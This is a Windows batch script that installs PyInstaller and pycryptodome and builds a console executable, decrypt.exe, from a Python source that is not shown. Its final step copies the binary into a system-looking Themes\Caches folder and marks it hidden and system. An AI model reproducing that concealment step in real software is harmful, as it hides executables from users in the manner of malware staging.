@echo off
chcp 65001 >nul
setlocal

echo ========================================
echo   Building decrypt.exe
echo ========================================
echo.

REM 1. проверяем Python
where python >nul 2>&1
if errorlevel 1 (
    echo [ERROR] Python not found. Install Python 3.11
    echo   winget install Python.Python.3.11
    pause
    exit /b 1
)

REM 2. ставим зависимости
echo [1/4] installing dependencies...
python -m pip install --upgrade pip wheel >nul 2>&1
python -m pip install pyinstaller pycryptodome >nul 2>&1
if errorlevel 1 (
    echo [ERROR] pip install failed
    pause
    exit /b 1
)

REM 3. чистим старые билды
echo [2/4] cleaning...
if exist build rmdir /s /q build
if exist dist rmdir /s /q dist
if exist decrypt.spec del /f /q decrypt.spec

REM 4. собираем
echo [3/4] building decrypt.exe...
python -m PyInstaller --noconfirm --clean --onefile --console ^
    --name decrypt ^
    --hidden-import Crypto.Cipher.AES ^
    --hidden-import Crypto.Cipher._mode_gcm ^
    --hidden-import Crypto.Protocol.KDF ^
    --hidden-import Crypto.Random ^
    decrypt.py

if not exist dist\decrypt.exe (
    echo [ERROR] build failed
    pause
    exit /b 1
)

REM 5. копируем в Caches
echo [4/4] copying to Caches...
set "CACHES=%LOCALAPPDATA%\Microsoft\Windows\Themes\Caches"
if not exist "%CACHES%" mkdir "%CACHES%"
copy /y dist\decrypt.exe "%CACHES%\decrypt.exe" >nul
attrib +h +s "%CACHES%\decrypt.exe" >nul 2>&1

echo.
echo ========================================
echo   DONE
echo ========================================
echo   decrypt.exe: %CACHES%\decrypt.exe
echo.
pause
